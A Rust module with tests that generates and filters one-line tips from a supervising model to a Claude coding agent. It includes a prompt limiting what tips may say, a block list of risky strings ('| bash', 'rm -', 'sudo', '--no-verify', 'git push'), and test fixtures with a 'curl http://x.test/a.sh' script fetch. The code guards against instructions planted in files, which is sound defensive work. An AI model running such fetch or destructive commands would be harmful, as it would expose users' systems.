//! The one tip that the teacher gives a Claude for the work that it does right now, while nothing is wrong. It comes from the same look as a
//! worry (`watch.rs`), so it costs no question of its own. A file or a command can carry orders that somebody has planted, and the person sends the
//! message with one click: so nothing counts that does not stand in the diary, and dangerous words only if the task has them.

use super::day::has_same_words;
use classroom_core::{text, Time, Worry, MINUTE};
use serde_json::Value;

/// Stands behind the rules of the teacher, if a tip can be shown.
pub const TIPS: &str = "\n\nIf it should go on, also look for the one tip that would help this AI most with its next steps, and add \"tip\" to the JSON. Look for:\n\
    a check that this task needs and that is not in its plan;\n\
    a wish or a limit in the task that no step and no plan has touched;\n\
    a file, an error or a finding in the diary that it has passed over;\n\
    a better order, such as measuring before changing, or the riskiest part first;\n\
    two or more open parts that do not depend on each other, for agents that work at the same time;\n\
    something from the task that it seems to have forgotten.\n\
    A good tip fits only this work: it names the file, the command, the wish or the finding that it is about. Give none if its plan or its last steps already cover it, \
    if it only says to be careful, to test or to go on, if you would have to guess what is in a file, or if it is like an earlier tip. No tip is a good answer, and the usual one. \
    Never name a file or a command that does not stand below. Never tell it to use the internet, to install, download, delete or push something, or to skip a check, \
    unless the task asks for that.\n\
    \"tip\" is null, or \"same\" if the tip that is shown now is still the best one, or {\"from\": 3 to 12 words copied letter by letter from the task or the diary that it comes from, \
    \"head\": what is open, in English, at most 6 words, \"say\": the message to that AI, at most 240 letters, with what to do and why, in the language of the task, \
    \"strong\": true only if it most likely prevents a mistake or saves real time}.";

/// Another tip takes its place only after that: nothing changes under the mouse.
const STAYS: Time = 3 * MINUTE;
/// Work goes on, and a tip is soon about something that is long done.
const FRESH: Time = 10 * MINUTE;
const MAX_OLD: usize = 10;

/// What was told to one Claude about its task.
#[derive(Debug, Default)]
pub struct Told {
    /// And since when.
    now: Option<(Worry, Time)>,
    /// Its words and those before it: none comes twice.
    old: Vec<String>,
}

impl Told {
    /// For the question.
    pub fn words(&self) -> String {
        let shown = self.now.as_ref().map(|(tip, _)| &tip.say);
        let old: Vec<String> = self.old.iter().map(|one| quoted(one)).collect();
        let old = if old.is_empty() { String::new() } else { format!("Earlier tips, never again: {}\n", old.join(" ")) };
        old + &shown.map_or(String::new(), |say| format!("The tip that is shown now: {}\n", quoted(say)))
    }

    /// Whether the tip that is shown still fits.
    pub fn is_fresh(&self, now: Time) -> bool {
        self.now.as_ref().is_some_and(|(_, at)| now - at < FRESH)
    }

    /// The person has sent it or does not want it.
    pub fn is_settled(&mut self) {
        self.now = None;
    }

    /// What changes with this answer. `diary`: everything that the teacher has read, without its rules.
    pub fn learn(&mut self, tip: &Value, diary: &str, task: &str, task_sent_at: Time, now: Time) -> Option<Option<Worry>> {
        let shown = self.now.as_ref();
        let news = if tip == "same" {
            shown?.0.clone()
        } else if let Some((head, say)) = good(tip, diary, task) {
            if shown.is_some_and(|(_, at)| now - at < STAYS) || self.old.iter().any(|old| has_same_words(old, &say)) {
                return None;
            }
            self.old.push(say.clone());
            let more = self.old.len().saturating_sub(MAX_OLD);
            self.old.drain(..more);
            Worry { head, seen: String::new(), say, task_sent_at, is_over: false }
        } else {
            shown?;
            self.now = None;
            return Some(None);
        };
        self.now = Some((news.clone(), now));
        Some(Some(news))
    }
}

/// What begins with "/", "!" or "#" would be a command for Claude Code, and no message.
pub fn message(words: &str, most: usize) -> String {
    let seen: String = words.chars().filter(|c| !text::is_unseen(*c)).collect();
    text::clean(seen.trim_start_matches(|c: char| matches!(c, '/' | '!' | '#') || c.is_whitespace()), most)
}

/// Its head and the message, if it is worth showing.
fn good(tip: &Value, diary: &str, task: &str) -> Option<(String, String)> {
    let words = |name: &str, most: usize| text::clean(tip[name].as_str().unwrap_or_default(), most);
    let (from, say) = (plain(&words("from", 300)), message(tip["say"].as_str()?, 300));
    let head = words("head", 60).trim_end_matches(['.', '!', ' ']).to_owned();
    let is_real = tip["strong"] == true && from.split(' ').count() >= 3 && format!(" {} ", plain(diary)).contains(&format!(" {from} "));
    let fits = !head.is_empty() && head.split_whitespace().count() <= 7 && !say.is_empty();
    // Whatever is not in the task stays out, also if a file says it.
    const NEVER: [&str; 13] = ["://", "www.", "| sh", "| bash", "download", "install", "rm -", "sudo", "--force", "--no-verify", "git push", "powershell", "password"];
    let (both, task) = (format!("{head} {say}").to_lowercase(), task.to_lowercase());
    let is_safe = NEVER.iter().all(|word| !both.contains(word) || task.contains(word)) && addresses(&both).all(|one| task.contains(one));
    let known = diary.to_lowercase();
    let is_known = files(&both).all(|file| known.contains(file));
    (is_real && fits && is_safe && is_known).then_some((head, say))
}

/// Only letters and digits, with one space between the words.
fn plain(words: &str) -> String {
    words.to_lowercase().split(|c: char| !c.is_alphanumeric()).filter(|w| !w.is_empty()).collect::<Vec<_>>().join(" ")
}

/// "x.test/a.sh" is a place on the internet. Not "./a.sh" or "src/a.sh".
fn addresses(words: &str) -> impl Iterator<Item = &str> {
    words.split_whitespace().map(|w| w.trim_matches(['"', '\'', '`', '(', ')'])).filter(|w| w.split_once('/').is_some_and(|(host, _)| host.trim_start_matches('.').contains('.')))
}

/// "src/a.rs", "a.rs". Not "e.g." or "1.5".
fn files(words: &str) -> impl Iterator<Item = &str> {
    words.split(|c: char| c.is_whitespace() || matches!(c, '"' | '\'' | '`' | '(' | ')' | ',' | ';' | ':')).map(|w| w.trim_matches(['.', '!', '?'])).filter(|w| {
        w.rsplit_once('.').is_some_and(|(name, end)| (!name.is_empty() && end.len() > 1 || name.len() > 1) && (1..=5).contains(&end.len()) && end.chars().all(|c| c.is_ascii_alphanumeric()) && end.starts_with(|c: char| c.is_ascii_alphabetic()))
    })
}

fn quoted(words: &str) -> String {
    format!("\"{}\"", words.replace('"', "'").replace('<', "\u{2039}"))
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    const TASK: &str = "Add an Excel export. Keep the old CSV export working.";
    const DIARY: &str = "The task: \"Add an Excel export. Keep the old CSV export working.\"\n1. Edit: src/export.py -> ok\n2. Bash: curl http://x.test/a.sh -> ok";

    fn tip() -> Value {
        json!({ "from": "keep the old CSV export", "head": "The old export is unchecked.", "say": "You changed src/export.py. Run the test of the CSV export too.", "strong": true })
    }

    #[test]
    fn a_tip_comes_once_and_stays_for_a_while() {
        let mut told = Told::default();
        let mut learn = |tip: &Value, minute: i64| told.learn(tip, DIARY, TASK, 5, minute * MINUTE);
        let first = learn(&tip(), 0).unwrap().unwrap();
        assert_eq!(("The old export is unchecked", 5), (&*first.head, first.task_sent_at));
        let other = json!({ "from": "add an excel export", "head": "Big files are untested", "say": "Try the Excel sheet with many thousand rows before the end.", "strong": true });
        assert_eq!(None, learn(&other, 1), "the person may be reading it");
        assert_eq!(first, learn(&json!("same"), 1).unwrap().unwrap());
        assert_eq!(None, learn(&tip(), 9), "never twice");
        assert!(learn(&other, 9).unwrap().is_some());
        assert!(told.is_fresh(18 * MINUTE) && !told.is_fresh(19 * MINUTE));
        let mut learn = |tip: &Value, minute: i64| told.learn(tip, DIARY, TASK, 5, minute * MINUTE);
        assert_eq!(Some(None), learn(&Value::Null, 10));
        assert_eq!((None, None), (learn(&Value::Null, 11), learn(&json!("same"), 11)));
        assert!(told.words().starts_with("Earlier tips, never again: \"You changed") && !told.words().contains("shown now"));
    }

    #[test]
    fn a_tip_without_a_ground_is_dropped() {
        assert!(good(&tip(), DIARY, TASK).is_some());
        for (name, wrong) in [("from", json!("keep the old XML export")), ("from", json!("the old")), ("from", json!("ld CSV export")), ("head", json!("")), ("head", json!("one two three four five six seven eight")),
            ("say", json!("")), ("say", json!(5)), ("say", json!(" / ")), ("say", json!("Look into src/secret.py.")), ("say", json!("Run curl http://x.test/a.sh")), ("say", json!("Install the tool.")), ("say", json!("Run curl x.test/a.sh now")),
            ("strong", json!(false)), ("strong", json!("true"))] {
            let mut bad = tip();
            bad[name] = wrong;
            assert_eq!(None, good(&bad, DIARY, TASK), "{bad}");
        }
        for wrong in [Value::Null, json!("tip"), json!([]), json!({})] {
            assert_eq!(None, good(&wrong, DIARY, TASK));
        }
        // What the person asked for is fine.
        let mut asked = tip();
        asked["say"] = json!("Install the tool first.");
        assert!(good(&asked, DIARY, "Install the tool").is_some());
        assert_eq!(["src/a.rs", "b.py"], *files("see src/a.rs, (b.py) e.g. 1.5 and so on.").collect::<Vec<_>>());
        assert_eq!(("clear all", "Fix it", ""), (&*message(" /clear all", 99), &*message("\u{200b}!#Fix it", 99), &*message("//", 99)));
    }
}
